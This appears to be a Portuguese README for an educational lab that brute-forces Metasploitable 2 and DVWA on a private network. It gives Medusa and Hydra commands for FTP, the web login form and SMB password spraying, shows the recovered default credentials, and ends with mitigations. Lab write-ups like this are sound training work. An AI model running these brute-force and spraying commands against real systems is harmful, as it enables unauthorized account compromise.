# Projeto Prático — Auditoria de Segurança com Kali Linux, Medusa e Ambientes Vulneráveis

## Visão Geral

Este projeto foi desenvolvido com o objetivo de simular cenários reais de auditoria de segurança utilizando o Kali Linux e a ferramenta Medusa em um ambiente controlado e isolado.

A proposta consiste em realizar testes de força bruta contra diferentes serviços vulneráveis presentes no Metasploitable 2 e no DVWA (Damn Vulnerable Web Application), documentando todas as etapas, desde a configuração do laboratório até as recomendações de mitigação.

---

# Estrutura do Repositório

```bash
medusa-bruteforce-lab/
├── README.md
├── wordlists/
├── scripts/
├── notes/
└── images/
```

---

# Tecnologias Utilizadas

- Kali Linux
- Medusa
- Hydra
- Nmap
- Enum4linux
- DVWA
- Metasploitable 2
- VirtualBox

---

# Configuração do Ambiente

## Máquinas Virtuais

| VM | IP |
|---|---|
| Kali Linux | 192.168.56.10 |
| Metasploitable 2 | 192.168.56.20 |

---

# Descoberta de Serviços

```bash
nmap -sV 192.168.56.20
```

Serviços encontrados:

- FTP
- SSH
- HTTP
- SMB

---

# Ataque FTP com Medusa

```bash
medusa -h 192.168.56.20 -U users.txt -P passwords.txt -M ftp
```

Resultado:

```text
USER: msfadmin
PASSWORD: msfadmin
```

---

# Ataque DVWA

```bash
hydra -l admin -P passwords.txt 192.168.56.20 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

---

# Password Spraying SMB

```bash
medusa -h 192.168.56.20 -U smb_users.txt -p msfadmin -M smbnt
```

---

# Mitigações

- MFA
- Rate limiting
- Senhas fortes
- Bloqueio por tentativas
- Monitoramento de logs

---

# Aviso Legal

Projeto desenvolvido exclusivamente para fins educacionais em ambiente controlado.
